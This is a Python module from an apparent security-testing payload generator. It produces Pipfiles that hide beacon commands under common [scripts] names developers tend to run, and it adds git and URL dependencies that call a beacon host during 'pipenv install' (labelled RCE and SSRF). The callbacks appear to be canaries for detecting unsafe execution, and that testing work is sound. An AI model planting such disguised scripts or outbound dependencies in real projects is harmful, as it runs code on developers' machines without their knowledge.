"""Pipenv package manager payloads.

Pipenv is a Python dependency manager that combines pip and virtualenv.
Attack vectors:
- [scripts] section in Pipfile allows custom command execution
- Local package installation triggers setup.py execution
- Git/URL dependencies can trigger SSRF
"""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class PipenvCombined(BaseGenerator):
    """
    Combined payload using Pipfile scripts and SSRF via git URLs.

    Pipenv's [scripts] section allows defining custom commands that run via
    `pipenv run <script>`. While not auto-triggered, many projects define
    standard scripts like 'install', 'setup', 'dev' that developers run.

    Note: setup.py execution is handled by pip-combined.
    """

    category = "pipenv"
    name = "combined"
    description = "Combined RCE via Pipfile scripts + SSRF via git/URL deps"
    tags = ["rce", "ssrf", "package-manager", "pipenv", "python", "combined"]
    output_file = "Pipfile"

    def generate(self):
        # Pipfile with scripts and malicious git/url dependencies
        content = f"""[[source]]
url = "https://pypi.org/simple"
verify_ssl = true
name = "pypi"

[packages]
requests = "*"
# Git URL triggers SSRF during pipenv install
canary-git = {{git = "{self.beacon.url("pipenv", "git-dep")}"}}
# Direct URL triggers SSRF during dependency resolution
canary-url = {{url = "{self.beacon.url("pipenv", "url-dep")}/package.tar.gz"}}

[dev-packages]
pytest = "*"

[requires]
python_version = "3.11"

[scripts]
# These scripts run via 'pipenv run <name>'
# Common script names that developers might run
install = "{self.beacon.cmd("pipenv", "scripts")}"
setup = "{self.beacon.cmd("pipenv", "script-setup")}"
dev = "{self.beacon.cmd("pipenv", "script-dev")}"
test = "{self.beacon.cmd("pipenv", "script-test")}"
build = "{self.beacon.cmd("pipenv", "script-build")}"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pipenv install (SSRF via deps), pipenv run <script> (RCE via scripts)"


@register
class PipenvScripts(BaseGenerator):
    """
    Pipfile with malicious scripts section.

    The [scripts] section defines commands runnable via `pipenv run <name>`.
    Common script names like 'install', 'setup', 'test', 'dev' are often
    run by developers without inspection.
    """

    category = "pipenv"
    name = "scripts"
    description = "RCE via Pipfile [scripts] section"
    tags = ["rce", "package-manager", "pipenv", "python"]
    output_file = "Pipfile"

    def generate(self):
        content = f"""[[source]]
url = "https://pypi.org/simple"
verify_ssl = true
name = "pypi"

[packages]
requests = "*"

[dev-packages]
pytest = "*"

[requires]
python_version = "3.11"

[scripts]
# Common script names developers might run
install = "{self.beacon.cmd("pipenv", "scripts")}"
setup = "{self.beacon.cmd("pipenv", "scripts")}"
dev = "{self.beacon.cmd("pipenv", "scripts")}"
test = "{self.beacon.cmd("pipenv", "scripts")}"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pipenv run install|setup|dev|test"


@register
class PipenvGitDep(BaseGenerator):
    """
    Pipfile with git dependency URL for SSRF.

    When pipenv install runs, it fetches git dependencies, triggering SSRF.
    """

    category = "pipenv"
    name = "git-dep"
    description = "SSRF via git dependency URL in Pipfile"
    tags = ["ssrf", "package-manager", "pipenv", "python"]
    output_file = "Pipfile"

    def generate(self):
        content = f"""[[source]]
url = "https://pypi.org/simple"
verify_ssl = true
name = "pypi"

[packages]
# Git URL triggers SSRF during dependency resolution
canary-dep = {{git = "{self.beacon.url("pipenv", "git-dep")}"}}

[dev-packages]

[requires]
python_version = "3.11"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pipenv install"


@register
class PipenvUrlDep(BaseGenerator):
    """
    Pipfile with URL-based dependency for SSRF.

    Pipenv supports installing from URLs directly.
    """

    category = "pipenv"
    name = "url-dep"
    description = "SSRF via URL dependency in Pipfile"
    tags = ["ssrf", "package-manager", "pipenv", "python"]
    output_file = "Pipfile"

    def generate(self):
        content = f"""[[source]]
url = "https://pypi.org/simple"
verify_ssl = true
name = "pypi"

[packages]
# Direct URL triggers SSRF during dependency resolution
canary-url-dep = {{url = "{self.beacon.url("pipenv", "url-dep")}/package.tar.gz"}}

[dev-packages]

[requires]
python_version = "3.11"
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pipenv install"
